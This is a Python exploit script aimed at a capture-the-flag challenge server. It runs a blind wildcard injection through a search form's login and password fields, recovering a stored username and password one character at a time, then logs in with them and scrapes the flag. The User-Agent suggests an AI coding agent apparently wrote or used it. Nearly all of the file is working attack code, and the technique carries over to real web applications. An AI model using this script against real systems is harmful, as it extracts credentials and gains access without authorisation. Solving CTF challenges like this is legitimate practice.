#!/usr/bin/env python3
import html
import re
import string
import sys
import time
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10358/"
ALPHABET = string.ascii_lowercase + string.digits + "-"


def clean(s):
    return re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", html.unescape(s))).strip()


def post(field, pattern):
    body = urllib.parse.urlencode({"search": "search", field: pattern}).encode()
    for _ in range(3):
        try:
            req = urllib.request.Request(
                BASE,
                data=body,
                headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-positional/1.0"},
            )
            with urllib.request.urlopen(req, timeout=12) as r:
                text = r.read().decode("utf-8", "replace")
            return [clean(x) for x in re.findall(r"<h2>(.*?)</h2>", text, re.S)]
        except Exception:
            time.sleep(0.5)
    raise RuntimeError(f"request failed for {field}={pattern!r}")


def recover_for_org(org, field, length):
    prefix = ""
    for pos in range(length):
        hits = []
        for ch in ALPHABET:
            pat = prefix + ch + "_" * (length - pos - 1)
            ns = post(field, pat)
            if org in ns:
                hits.append(ch)
        print(f"{org} {field} pos={pos} prefix={prefix!r} hits={hits}", flush=True)
        if len(hits) != 1:
            return prefix, hits
        prefix += hits[0]
    return prefix, []


def try_login(login_value, password_value):
    body = urllib.parse.urlencode({"login": "login", "user##login": login_value, "user##password": password_value}).encode()
    req = urllib.request.Request(BASE, data=body, headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-positional/1.0"})
    with urllib.request.urlopen(req, timeout=12) as r:
        text = r.read().decode("utf-8", "replace")
    c = clean(text)
    flags = re.findall(r"FLAG-[A-Za-z0-9_.:-]+|[A-Z0-9_]+\\{[^}]+\\}", c)
    print(f"LOGIN {login_value!r}:{password_value!r} invalid={'Invalid credentials' in c} flags={flags}")
    print(c[:900])
    return flags


def main():
    targets = [
        ("The Rabbit Hole Farm", "user##login", 7),
        ("The Rabbit Hole Farm", "user##password", 6),
    ]
    recovered = {}
    for org, field, length in targets:
        val, amb = recover_for_org(org, field, length)
        recovered[field] = val
        print(f"RECOVERED {org} {field} value={val!r} ambiguity={amb}", flush=True)
    try_login(recovered.get("user##login", ""), recovered.get("user##password", ""))


if __name__ == "__main__":
    sys.exit(main())
